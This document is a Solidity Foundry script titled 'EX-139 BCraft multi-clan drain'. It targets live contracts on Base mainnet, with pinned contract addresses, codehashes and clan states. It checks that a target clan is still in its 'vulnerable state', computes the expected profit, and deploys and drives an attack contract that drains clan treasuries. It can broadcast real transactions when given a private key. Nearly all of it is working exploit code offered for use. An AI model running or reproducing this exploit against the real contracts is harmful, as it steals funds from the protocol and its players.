// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Script} from "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";
import {BcraftAttack} from "../src/BcraftAttack.sol";

interface IClanCheck {
    function clans(uint256) external view returns (string memory, uint256, address, uint256, uint256, bool);
    function totalClans() external view returns (uint256);
    function protocolFeePercentage() external view returns (uint256);
    function clanTreasuryFeePercentage() external view returns (uint256);
    function clanFightWinningsBps() external view returns (uint256);
    function clanBattle() external view returns (address);
    function soulboundPlayer() external view returns (address);
    function protocolFeeDest() external view returns (address);
    function owner() external view returns (address);
    function getBuyPriceAfterFee(uint256, uint256) external view returns (uint256);
}
interface IBattleCheck {
    function battleCooldown() external view returns (uint256);
    function clanBuilder() external view returns (address);
    function owner() external view returns (address);
}
interface IMineCheck {
    function getClanOffensivePower(uint256) external view returns (uint256);
    function getClanDefensivePower(uint256) external view returns (uint256);
}
interface IGasOracle {
    function l1BaseFee() external view returns (uint256);
}

/// @notice EX-139 BCraft multi-clan drain. Reads PRIVATE_KEY/RPC_URL from env only (RPC via --rpc-url).
///         Default run is preflight/simulation: no broadcast without DRY_RUN=0, PRIVATE_KEY,
///         CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX139 and forge script --broadcast.
///         Actions: preflight | deploy | prepare | deploy_and_prepare | attempt (CLAN_ID) | exit
contract Execute is Script {
    address constant CLAN = 0x0De0D0cF717af57D2101F6Be0962fA890c1FBeC6;
    address constant CLAN_IMPL = 0x53412C059B17FcBf71DeB837dbF359Fc22FAc256;
    address constant BATTLE = 0x1b558ceBd2dC02941d7B4e45c4C6De676750D54a;
    address constant BATTLE_IMPL = 0xF09FC11856E71Ee2bd81c972c96c9C2f06653620;
    address constant MINE = 0x7BaEA50509d5d742909592CF045101526b306bE4;
    address constant MINE_IMPL = 0x93d5793DDc662D8B97EB7ba0feF3Dd2585a04511;
    address constant BCP = 0xae419f8DE6D6080377b201bEc895b17624cBcC97;
    address constant FEE_DEST = 0xECf791CB70dDDe0f61626bE2D0A1cB24Fb453b5f;
    address constant FEE_DEST_IMPL = 0xfb1bffC9d739B8D520DaF37dF666da4C687191EA;

    bytes32 constant H_CLAN_PROXY = 0x0d80b1334c35e11441bbbe79e86d5268f8ca0bca9f064e36a2a6cf03fd163094;
    bytes32 constant H_CLAN_IMPL = 0x8d795ec5c16a92dad1f68f97bbf89e731dfdcc5afabf30992e8aea7377f0c882;
    bytes32 constant H_BATTLE_PROXY = 0xbae0843f26077cd6235c9281ea7290eb01126a8dde28c43cc43756a77b247b21;
    bytes32 constant H_BATTLE_IMPL = 0x407fa1efbfa65390e664340d475d5fc1df4f6b10453ac2f695fb07a3864ba858;
    bytes32 constant H_MINE_PROXY = 0x82a7828bfb983ade31ea927265cd42ab15dc929e7dfbf3819ecdb6302b09dc8a;
    bytes32 constant H_MINE_IMPL = 0x8f14759b4c7f74a31599eb743f05f01d9ca1c453d0f9a9322b93a7a56fc76e8e;
    bytes32 constant H_BCP = 0x87400a79ee50e8f677d368a6662825ecb878a6a08bc6f272ef55d673cadb298e;

    uint256 constant ENEMY_T0 = 14_487_500_000_000_000;
    uint256 constant ENEMY_W0 = 95_109_375_000_000;
    uint256 constant EXPECTED_NET = 9_325_000_000_000_000;

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }

    function _checkClan(uint256 id, uint256 supply, uint256 treasury, uint256 winnings, uint256 buy1) internal view {
        (,,, uint256 tr, uint256 win, bool ex) = IClanCheck(CLAN).clans(id);
        require(ex, "clan missing");
        (, uint256 sup, , , , ) = IClanCheck(CLAN).clans(id);
        require(sup == supply, "clan supply changed");
        require(tr == treasury, "clan treasury changed");
        require(win == winnings, "clan winnings changed");
        require(IClanCheck(CLAN).getBuyPriceAfterFee(id, 1) == buy1, "clan buy price changed");
    }

    function preflightChecks() public view {
        require(block.chainid == 8453, "ABORT: chain id != Base 8453");
        require(keccak256(CLAN.code) == H_CLAN_PROXY, "ABORT: clan proxy codehash changed");
        require(keccak256(CLAN_IMPL.code) == H_CLAN_IMPL, "ABORT: clan impl codehash changed");
        require(keccak256(BATTLE.code) == H_BATTLE_PROXY, "ABORT: battle proxy codehash changed");
        require(keccak256(BATTLE_IMPL.code) == H_BATTLE_IMPL, "ABORT: battle impl codehash changed");
        require(keccak256(MINE.code) == H_MINE_PROXY, "ABORT: mine proxy codehash changed");
        require(keccak256(MINE_IMPL.code) == H_MINE_IMPL, "ABORT: mine impl codehash changed");
        require(keccak256(BCP.code) == H_BCP, "ABORT: soulbound codehash changed");
        require(IClanCheck(CLAN).totalClans() == 16, "ABORT: totalClans changed");
        require(IClanCheck(CLAN).protocolFeePercentage() == 30_000_000_000_000_000, "ABORT: protocol fee changed");
        require(IClanCheck(CLAN).clanTreasuryFeePercentage() == 50_000_000_000_000_000, "ABORT: treasury fee changed");
        require(IClanCheck(CLAN).clanFightWinningsBps() == 3000, "ABORT: winnings bps changed");
        require(IClanCheck(CLAN).clanBattle() == BATTLE, "ABORT: clanBattle changed");
        require(IClanCheck(CLAN).soulboundPlayer() == BCP, "ABORT: soulbound changed");
        require(IClanCheck(CLAN).protocolFeeDest() == FEE_DEST, "ABORT: protocolFeeDest changed");
        require(IBattleCheck(BATTLE).battleCooldown() == 86400, "ABORT: cooldown changed");
        require(IBattleCheck(BATTLE).clanBuilder() == MINE, "ABORT: clanBuilder changed");
        require(IClanCheck(CLAN).owner() == IBattleCheck(BATTLE).owner(), "ABORT: owner mismatch");

        // Target clan 7 state must equal the pinned vulnerable state
        _checkClan(7, 13, ENEMY_T0, ENEMY_W0, 11_407_500_000_000_000);
        // Four optimal attacker clans, exact pinned state (supply, treasury, winnings, buy1)
        _checkClan(15, 1, 0, 28_013_473_169_062, 67_500_000_000_000);
        _checkClan(16, 2, 3_125_000_000_000, 39_296_931_218_343, 270_000_000_000_000);
        _checkClan(13, 1, 188_875_000_000_000, 36_411_176_728_125, 67_500_000_000_000);
        _checkClan(11, 4, 3_603_000_625_000, 231_759_120_937_500, 1_080_000_000_000_000);

        // Post-buy win thresholds must be >=1% (Mine powers scale linearly with clan supply)
        uint256 def7 = IMineCheck(MINE).getClanDefensivePower(7);
        require(def7 == 5395, "ABORT: clan7 defense changed");
        uint256[4] memory ids = [uint256(15), 16, 13, 11];
        uint256[4] memory pcts;
        for (uint256 i = 0; i < 4; i++) {
            (, uint256 sup, , , , ) = IClanCheck(CLAN).clans(ids[i]);
            uint256 off = IMineCheck(MINE).getClanOffensivePower(ids[i]);
            uint256 offAfter = (off * (sup + 1)) / sup;
            pcts[i] = (100 * offAfter) / (offAfter + def7);
            require(pcts[i] >= 1, "ABORT: win threshold zero");
        }
        console2.log("EX139-chain-id", block.chainid);
        console2.log("EX139-enemy-treasury-wei", ENEMY_T0);
        console2.log("EX139-pct-15", pcts[0]);
        console2.log("EX139-pct-16", pcts[1]);
        console2.log("EX139-pct-13", pcts[2]);
        console2.log("EX139-pct-11", pcts[3]);
        console2.log("EX139-expected-net-profit-wei", EXPECTED_NET);
    }

    function run() external {
        uint256 dryRun = vm.envOr("DRY_RUN", uint256(1));
        string memory action = vm.envOr("ACTION", string("preflight"));
        preflightChecks();
        if (_eq(action, "preflight")) {
            uint256 gp = tx.gasprice;
            uint256 l1 = IGasOracle(0x420000000000000000000000000000000000000F).l1BaseFee();
            console2.log("EX139-gasprice-wei", gp);
            console2.log("EX139-l1-basefee-wei", l1);
            console2.log("EX139-PREFLIGHT_OK");
            return;
        }

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address sender = vm.envOr("SENDER_ADDRESS", address(0));
        if (sender == address(0) && pk != 0) sender = vm.addr(pk);
        if (sender == address(0)) sender = address(0x000000000000000000000000000000000000bEEF);
        bool broadcast = dryRun == 0;
        if (broadcast) {
            require(pk != 0, "ABORT: PRIVATE_KEY required");
            require(
                keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) ==
                    keccak256(bytes("YES_I_UNDERSTAND_EX139")),
                "ABORT: CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX139 required"
            );
            require(sender == vm.addr(pk), "ABORT: SENDER_ADDRESS != PRIVATE_KEY address");
            vm.startBroadcast(pk);
        } else {
            vm.deal(sender, 1 ether);
            vm.startPrank(sender);
        }

        if (_eq(action, "deploy")) {
            BcraftAttack a = new BcraftAttack();
            console2.log("EX139-attack-contract", address(a));
        } else if (_eq(action, "prepare")) {
            address a = vm.envAddress("ATTACK_CONTRACT");
            require(a != address(0), "ABORT: ATTACK_CONTRACT required");
            (uint256 total,) = BcraftAttack(payable(a)).expectedCosts();
            BcraftAttack(payable(a)).prepareAll{value: total}();
            console2.log("EX139-prepared-value-wei", total);
        } else if (_eq(action, "deploy_and_prepare")) {
            BcraftAttack a = new BcraftAttack();
            (uint256 total,) = a.expectedCosts();
            a.prepareAll{value: total}();
            console2.log("EX139-attack-contract", address(a));
            console2.log("EX139-prepared-value-wei", total);
        } else if (_eq(action, "attempt")) {
            address a = vm.envAddress("ATTACK_CONTRACT");
            uint256 cid = vm.envUint("CLAN_ID");
            require(a != address(0), "ABORT: ATTACK_CONTRACT required");
            BcraftAttack(payable(a)).attempt(cid);
            console2.log("EX139-attempt-succeeded-clan", cid);
        } else if (_eq(action, "exit")) {
            address a = vm.envAddress("ATTACK_CONTRACT");
            require(a != address(0), "ABORT: ATTACK_CONTRACT required");
            BcraftAttack(payable(a)).exitAll();
            console2.log("EX139-exitAll-done", a);
        } else {
            revert("ABORT: unknown ACTION");
        }

        if (broadcast) vm.stopBroadcast(); else vm.stopPrank();
    }
}
